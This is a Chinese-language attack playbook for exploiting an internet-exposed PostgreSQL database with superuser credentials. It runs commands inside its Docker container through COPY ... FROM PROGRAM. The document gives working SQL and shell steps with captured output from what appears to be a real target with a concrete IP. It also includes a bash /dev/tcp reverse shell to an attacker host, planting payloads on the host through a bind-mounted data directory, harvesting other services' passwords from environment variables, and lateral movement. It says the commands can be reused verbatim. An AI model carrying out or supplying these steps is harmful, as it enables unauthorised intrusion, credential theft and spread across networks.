# 公网暴露 PostgreSQL 超管口令 → COPY ... FROM PROGRAM 容器内命令执行

## 0. 指纹/入口确认

```bash
# 端口与 banner
nmap -Pn -p5432 -sV <IP>
# 或（无 nmap 时）
psql "host=<IP> port=5432 user=<u> password=<p> dbname=postgres connect_timeout=8"
```

宿主上若已有 shell，一条命令定位映射来源：

```bash
docker ps --format '{{.Names}}\t{{.Image}}\t{{.Ports}}' | grep -i 5432
# 典型回显：stock-postgres  postgres:15-alpine  0.0.0.0:5432->5432/tcp
docker inspect stock-postgres --format '{{range .Config.Env}}{{println .}}{{end}}' | grep -i POSTGRES
# 典型回显：POSTGRES_USER=stock  POSTGRES_PASSWORD=<REDACTED>
```

docker-proxy 的 `0.0.0.0:5432->5432/tcp` 意味着外部直连即进容器，不经过宿主 PG。

## 1. 登录 + 权限/拓扑判定

```bash
psql "host=<IP> port=5432 user=stock password=<REDACTED> dbname=stock_analysis sslmode=prefer connect_timeout=8" \
  -c "SELECT version(), current_user, session_user, inet_server_addr(), inet_client_addr();"
```

判据：
- `current_user = stock`，且 `SELECT rolsuper FROM pg_roles WHERE rolname='stock';` 为 `t` → 超级用户，COPY PROGRAM 可用。
- `inet_server_addr()` 返回 `10.255.0.2` / `172.17.0.x` 之类私网 → 服务进程在容器内，公网只是端口映射。
- `inet_client_addr()` 返回自己的公网 IP → 确认走的是公网入站路径（不是本机 loopback）。

（`host all all all scram-sha-256` 在 pg_hba.conf 末行时，任意来源只要口令对就能连。）

## 2. 命令执行（核心）

```sql
CREATE TEMP TABLE cmdout(line text);
COPY cmdout FROM PROGRAM 'id; hostname; cat /etc/hostname';
SELECT line FROM cmdout;
```

实测回显：

```
COPY 7
uid=70(postgres) gid=70(postgres) groups=70(postgres)
e6ad99047893
e6ad99047893
```

- `uid=70(postgres)` = 以 postgres 服务进程身份在容器内执行；不是宿主 root。
- 一条 COPY 里多条命令用 `;` 即可；需要单独 stdout 时一次只跑一条更稳。
- 写文件方向：`COPY (SELECT 'content') TO PROGRAM 'cat > /path/file'`。
- 通道：`COPY ... FROM PROGRAM 'bash -c "bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1"'`（容器需有 bash；alpine 默认有 sh）。

## 3. 纯客户端容器打法（不装 psql）

```bash
docker run --rm --network bridge -e PGPASSWORD=<REDACTED> postgres:15-alpine \
  psql -h <IP> -p 5432 -U stock -d stock_analysis \
  -c "SELECT version(),current_user,inet_server_addr(),inet_client_addr();"
```

实测回显 `PostgreSQL 15.18 ... | stock | 10.255.0.2 | 106.14.253.125`。
同法从 docker0 内网（客户端 10.255.0.4）打 `10.255.0.2:5432` 也通 → 证明是网络服务面，可作内网横向入口。

## 4. 从容器到宿主/横向

```sql
SHOW data_directory;      -- 典型 /var/lib/postgresql/data
SHOW config_file;         -- 典型 /var/lib/postgresql/data/postgresql.conf
```

- 数据目录常为宿主目录 RW bind mount（本目标 `/var/lib/postgresql/data` ←→ 宿主 `/opt/<svc>/data/postgres`）。
  在该目录写文件 = 写到宿主对应目录，可用来投递后续 payload（注意属主 postgres，宿主侧需有服务会去读）。
- 容器内可直接读挂载进来的 env/secret；`COPY ... FROM PROGRAM 'env'` 常能捞出其它服务的口令。
- 同机其它容器的 5432/6379/3306 优先用容器内 10.x 地址直连（容器间不受宿主防火墙限制）。

## 5. 失败判据

| 现象 | 原因 |
|---|---|
| `FATAL: password authentication failed` (28P01) | 口令错/账号不存在 |
| `FATAL: no pg_hba.conf entry for host ...` | pg_hba 只允许 local/特定网段，公网路线断 |
| 连接超时/refused | 端口未映射或防火墙 |
| COPY PROGRAM 报 `must be superuser or ... pg_execute_server_program` | 该账号非超级用户，需先找 superuser（`SELECT rolname FROM pg_roles WHERE rolsuper;`） |
| `COPY 0` 但无回显行 | 命令输出为空或临时表列/换行处理问题，改用 `COPY cmdout FROM PROGRAM 'id 2>&1'` |

## 6. 脱敏说明

口令取自容器 `POSTGRES_PASSWORD`，本条目按规范以 `<REDACTED>` 表示；复用时从
`docker inspect`/compose `.env`/配置泄露处取原值。命令与 SQL 结构可原样复用。
